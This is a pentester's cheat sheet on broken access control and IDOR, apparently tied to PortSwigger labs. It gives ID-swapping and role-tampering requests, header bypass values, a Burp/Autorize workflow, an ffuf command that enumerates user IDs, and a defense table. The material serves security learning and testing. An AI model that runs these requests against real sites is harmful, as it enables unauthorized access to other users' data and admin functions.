# 🚪 Broken Access Control & IDOR
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app enforces *who you are* but not *what you're allowed to do/see* — you reach functions or objects that aren't yours.
>
> **FLOW:** MAP ROLES & OBJECTS → TAMPER ID / ROLE / PATH → REPLAY AS LOWER PRIV → CONFIRM UNAUTHORIZED ACCESS
>
> **PRIMARY CHECKS:** change an `id`/`uuid` · hit admin URLs as a user · tamper role cookie/JSON
>
> **GOAL:** Horizontal (other users' data) or vertical (admin functions) privilege escalation.

---

## 🎯 OBJECTIVE

Access control is the **#1 web risk** and the least automatable — it needs you to understand the app's roles and object ownership, then test every boundary. **IDOR** (Insecure Direct Object Reference) is the data flavour: swap an identifier and read/modify someone else's object. **Vertical** escalation is the function flavour: reach admin-only features as a normal user.

---

# 🔎 01 — METHODOLOGY

> [!CHECK]
> Work with **two accounts** (low-priv + victim/admin) side by side in Burp:
> - [ ] Catalogue every request that references an **ID, path, or role**.
> - [ ] Replay each privileged request using the **low-priv session** — does it still work?
> - [ ] Change identifiers to another user's and watch for their data.
> - [ ] Look for hidden admin endpoints (`/admin`, `robots.txt`, JS routes).

---

# 💥 02 — EXPLOITATION

## IDOR — horizontal
```http
GET /api/user/1337/account        → change to 1338, 1339...
GET /download?file=invoice_1001.pdf → invoice_1002.pdf
POST /api/orders/{uuid}            → swap another user's UUID (if guessable/leaked)
```

## Vertical — reach admin functions
```http
GET /admin                 as a normal user   (unprotected admin panel)
GET /admin/deleteUser?u=carlos
# "security by obscurity" — the panel is just hidden, not protected
```

## Parameter / role tampering
```text
?admin=true        roleid=2 → roleid=1        isAdmin=false → true
Cookie: Admin=false → true
JSON body: {"role":"user"} → {"role":"admin"}
```

## Method & header tricks
```text
POST blocked? try GET / PUT / PATCH on the same endpoint
X-Original-URL: /admin            X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1        (if admin is "internal only")
Referer-based checks → forge the Referer header
```

## Multi-step / forced browsing
> [!WHEN]
> Access control checked on step 1 of a flow but not step 2 — jump straight to the final action's endpoint.

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> A low-privileged session performs an admin action or reads another user's data. Prove it cross-account: the exact request that works for your user also returns **victim** data when you change only the identifier.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| **Deny by default** | Every request authorized server-side against the session |
| Check ownership, not just auth | "Is this object *yours*?" on every object access |
| Don't trust client role flags | Never rely on hidden fields, cookies, or `?admin=` |
| Centralize authorization | One enforcement layer, not per-endpoint ad-hoc checks |
| Unguessable references + check | UUIDs help but are not authorization |

---

# ⚡ 05 — QUICK REFERENCE

| Test | How |
|---|---|
| IDOR | increment/replace `id`/`uuid`, compare data |
| Admin panel | browse `/admin` as user |
| Role tamper | flip `role`/`isAdmin`/cookie |
| Method swap | `GET`→`POST`→`PUT` on same path |
| Header bypass | `X-Original-URL`, `X-Forwarded-For: 127.0.0.1` |
| Forced browse | skip to late-step endpoints |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Authentication ≠ authorization.** The app knowing who you are means nothing if it doesn't check what you may do. Test every ID, role, and privileged endpoint with a *lower* privileged session — two browsers/accounts side by side is the fastest method. Access control can't be found by scanners; it's manual, and it's where the highest-impact findings live.

---

# 🧰 OPERATOR ARSENAL

### Burp workflow (two accounts)
```text
1. Browse the app fully as ADMIN (or high-priv) → build site map.
2. Log in as LOW-PRIV in a 2nd browser; set Burp "Match & Replace" or
   the Autorize / AuthMatrix extension with the low-priv session cookie.
3. Autorize replays every admin request with the low-priv token → flags
   anything that still returns 200 + data = broken access control.
```
### ID / privilege tamper bank
```text
id=1→2   uuid swap   ?admin=true   roleid=2→1   isAdmin=false→true
X-Original-URL: /admin     X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1    X-Forwarded-Host: localhost
method swap: GET→POST→PUT→PATCH→DELETE     X-HTTP-Method-Override: PUT
```
### IDOR automation
```bash
ffuf -w 1-5000.txt -u 'https://site/api/user/FUZZ/profile' -H 'Cookie: session=LOW' -mc 200 -fr 'not authorized'
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Catalogued every ID / role / privileged endpoint
> - [ ] Replayed each privileged request with a LOW-priv session (Autorize)
> - [ ] Horizontal: swapped IDs to other users' objects
> - [ ] Vertical: hit `/admin` + admin functions as a normal user
> - [ ] Tried method swap + header overrides + forced browsing of late steps

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
